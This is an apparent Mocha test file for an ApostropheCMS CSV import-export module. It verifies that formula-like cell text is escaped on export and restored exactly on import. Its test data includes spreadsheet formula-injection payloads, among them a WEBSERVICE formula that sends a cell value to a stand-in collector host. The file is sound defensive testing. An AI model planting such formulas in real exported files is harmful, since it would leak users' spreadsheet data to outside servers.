const assert = require('node:assert/strict');
const fs = require('node:fs/promises');
const path = require('node:path');
const { parse } = require('csv-parse/sync');
const t = require('apostrophe/test-lib/util.js');
const csv = require('../lib/formats/csv.js');
const { getAppConfig, cleanData } = require('./util/index.js');

// Text that a spreadsheet would evaluate as a formula when opening an
// exported CSV file must be written as literal text, and must come back
// unchanged when that file is imported again.
describe('#csv - formulas', function() {
  this.timeout(t.timeout);

  const formulas = [
    '=HYPERLINK("http://evil.example/leak","Open report")',
    '=WEBSERVICE("https://collector.invalid/?x="&ENCODEURL(B2))',
    '=1+1',
    '+1+1',
    '-1+1',
    '@SUM(A1:A2)',
    '\t=1+1',
    '\r=1+1',
    '＝1+1'
  ];

  let apos;
  let importExportManager;
  let exportsPath;
  let tempPath;

  before(async function() {
    apos = await t.create({
      root: module,
      testModule: true,
      modules: getAppConfig()
    });
    importExportManager = apos.modules['@apostrophecms/import-export'];
    exportsPath = path.join(apos.rootDir, 'public/uploads/exports');
    tempPath = path.join(apos.rootDir, 'data/temp/csv-formulas');
    await fs.mkdir(tempPath, { recursive: true });
  });

  after(async function() {
    await cleanData([ exportsPath, tempPath ]);
    await t.destroy(apos);
  });

  function isFormula(cell) {
    return /^[=+\-@\t\r＝＋－＠]/.test(cell);
  }

  it('should export formula-like text as literal text', async function() {
    const req = apos.task.getReq({ mode: 'draft' });
    const ids = [];
    for (const title of [ ...formulas, 'ORDINARY-TEXT-CONTROL' ]) {
      const article = await apos.article.insert(req, {
        ...apos.article.newInstance(),
        title
      });
      ids.push(article._id);
    }

    const exportReq = apos.task.getReq({
      role: 'editor',
      mode: 'draft',
      body: {
        _ids: ids,
        type: 'article',
        formatName: 'csv'
      }
    });
    const { url } = await importExportManager.export(exportReq, apos.article);
    const file = path.join(exportsPath, path.basename(url));
    const rows = parse(await fs.readFile(file), { columns: true });

    const titles = rows.map(row => row.title);
    for (const formula of formulas) {
      assert.ok(titles.includes(`'${formula}`), `${JSON.stringify(formula)} should be escaped`);
    }
    assert.ok(titles.includes('ORDINARY-TEXT-CONTROL'));
    for (const row of rows) {
      for (const [ key, cell ] of Object.entries(row)) {
        assert.ok(!isFormula(cell), `${key} should not start a formula: ${JSON.stringify(cell)}`);
      }
    }

    const { docs } = await csv.input(file);
    assert.deepEqual(
      [ ...new Set(docs.map(doc => doc.title)) ].sort(),
      [ ...formulas, 'ORDINARY-TEXT-CONTROL' ].sort()
    );
  });

  it('should restore exported text exactly on import', async function() {
    const values = [
      ...formulas,
      '\t=1+1',
      '\r=1+1',
      '\'=1+1',
      '\'\'@x',
      '\'quoted',
      'it\'s',
      '-',
      ''
    ];
    const file = path.join(tempPath, 'round-trip.csv');
    await csv.output(file, {
      docs: values.map((value, i) => ({
        _id: `doc${i}`,
        value,
        count: -5,
        flag: true
      }))
    });

    const rows = parse(await fs.readFile(file), { columns: true });
    for (const row of rows) {
      assert.ok(!isFormula(row.value), JSON.stringify(row.value));
      assert.equal(row.count, '-5');
    }

    const { docs } = await csv.input(file);
    assert.deepEqual(docs.map(doc => doc.value), values);
    for (const doc of docs) {
      assert.equal(doc.count, -5);
      assert.equal(doc.flag, true);
    }
  });
});
